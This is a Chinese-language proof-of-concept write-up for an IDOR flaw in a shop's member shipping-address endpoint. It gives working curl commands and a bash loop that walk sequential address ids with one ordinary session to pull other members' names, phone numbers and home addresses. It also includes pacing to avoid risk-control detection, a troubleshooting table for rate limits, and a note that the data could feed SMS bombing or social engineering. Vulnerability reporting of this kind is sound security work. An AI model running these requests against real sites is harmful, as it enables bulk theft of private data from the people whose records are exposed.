# 会员收货地址接口 IDOR：改 path 里的自增 id 即读他人 PII

## 0. 结论

仅需**任意普通会员会话**（自建账号即可），`GET /mobile/address/editaddress/id/{n}` 对自增主键
不校验归属，可遍历读取全站他人收货地址的**姓名、手机号、详细住址、省市级**。

## 1. 前置条件

- 任意可登录的普通会员账号（本例用自建账号登录 `POST /signin`）。
- 登录后 `Set-Cookie: token=<HS256 JWT>`（`sub` = 自身 uid）。
- 串行请求，间隔 ≥1.2s（避免触发风控）。
- `curl -sk --noproxy '*'` 或 `requests(trust_env=False)` 直连。

## 2. 复现

```bash
H='https://<target>'; T='<JWT>'

# 2.1 基线（自身）
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/editaddress/id/<自身id>"
```

响应 200 / ~5.7KB，页面内嵌：

```html
<input type="hidden" id="info" value='{"id":3376,...,"uid":4,"name":"<本人>","mobile":"<本人手机>","address":"...","province_text":"...","city_text":"..."}'>
```

```bash
# 2.2 换 id（同一 Cookie，别的不动）
for i in 50 100 500 1000 2000 3000 5000; do
  printf 'id=%-6s ' "$i"
  curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/editaddress/id/$i" \
    | grep -oE "value='\{[^}]*\}'" | head -c 260; echo
  sleep 1.2
done
```

结果形态：`uid` 从自己的 `4` 变成 `302 / 558 / 2179 / 2268 / 11432 / 18291 / …`，
`name` / `mobile` / `address` 均为不同自然人 —— 同一 URL 只改了 id。

```bash
# 2.3 边界确认
curl -sk --noproxy '*' -H "Cookie: token=$T" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$H/mobile/address/editaddress/id/10000"
# → 500 6545B（ThinkPHP「系统发生错误」页）
```

## 3. 判据（三条齐 = 成立）

1. 同一会话、同一 URL，只改 path 里的 `id`，响应体 `info` 中的 `uid` 变成**他人 uid**；
2. `info` 里带出完整 `name` / `mobile` / `address` / `province_text` / `city_text`；
3. 不存在的 id 返回 **500（记录不存在）** 而不是 302→/signin 或统一空响应 ⇒ 只按主键查表，**没有任何归属校验**。

第 3 条用于排除"接口确实做了鉴权、只是返回了错误"的误判。

## 4. 影响

- `id` 为**全局自增**，可从 1 遍历到当前最大值，规模化导出全站会员的收货姓名 + 手机号 + 详细住址（PII）。
- 这些记录在站点上无公开入口、且必须持会话才能取，不属于公开数据。
- 组合风险：手机号 + 姓名可对接短信轰炸 / 口令找回 / 社工（未验证，不在本条主张范围内）。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 302 → /signin | 会话失效，或该实例对这个接口加了登录态校验（此时不成立） |
| 统一 500 / 空 `info` | 可能真有归属校验；用 2~3 个不同 id 交叉确认再下结论 |
| 200 但页面结构不同 | 该站改版：先抓一次自己的地址页，看 `info` 的真实字段名/容器 |
| `id` 不是连续自增 | 仍可抽样；判据只看"uid 是否变成他人"，不依赖连续性 |
| 请求被限流 / 返回验证码 | 降到 ≥1.2s 串行，减少采样量，不要批量扫 |

## 6. 检索词

IDOR、水平越权、越权访问、收货地址、editaddress、ThinkPHP、自增 id、PII、遍历、会员系统